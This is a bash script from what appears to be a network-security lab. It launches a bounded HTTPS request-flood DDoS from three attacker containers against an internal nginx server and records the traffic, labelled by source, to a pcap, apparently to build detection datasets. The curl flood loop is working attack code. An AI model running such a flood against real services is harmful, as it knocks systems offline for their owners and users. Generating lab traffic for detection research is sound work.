#!/usr/bin/env bash  
# DDoS: multi-source HTTPS request flood against nginx on server-b (files.corp.lab,  
# 10.10.10.11:443), launched from the three attacker containers (attacker on lan_a,  
# attacker-b on lan_b via r2/OSPF, attacker-c on lan_c via r3/OSPF), captured on r1's  
# servers-facing interface.  
# Isolated lab only: internal networks, the lab's own containers as sources and  
# target, bounded run (fixed DURATION/WORKERS).  
# Usage: lab/attacks/DDoS.sh <prefix> -> writes lab/captures/<prefix>_ddos.pcap  
set -euo pipefail  
source "$(dirname "$0")/lib_capture.sh"  
prefix="$1"  
victim=10.10.10.11  
victim_name=files.corp.lab  
port=443  
duration=20  
workers=10  
clients=("${attackers[@]}")   # one attacker per LAN; never the benign clients, whose IPs must stay benign  
init_capture  
  
echo "== DDoS: ${#clients[@]} sources x $workers workers x ${duration}s -> $victim_name:$port =="  
start_capture "${prefix}_ddos"  
for c in "${clients[@]}"; do  
  register_actor "captures/${prefix}_ddos.actors.txt" "$c" ATTACK  
  $compose exec -d "$c" sh -c "for i in \$(seq $workers); do  
       (end=\$((\$(date +%s) + $duration));  
        while [ \$(date +%s) -lt \$end ]; do  
          curl -sk -o /dev/null --max-time 2 https://$victim_name:$port/ || true  
        done) &  
     done; wait"  
  echo "  $c: $workers workers launched"  
done  
sleep "$((duration + 3))"   # attack window + drain so tail packets land in the pcap  
stop_capture "${prefix}_ddos"  
  
echo "done: lab/captures/${prefix}_ddos.pcap"  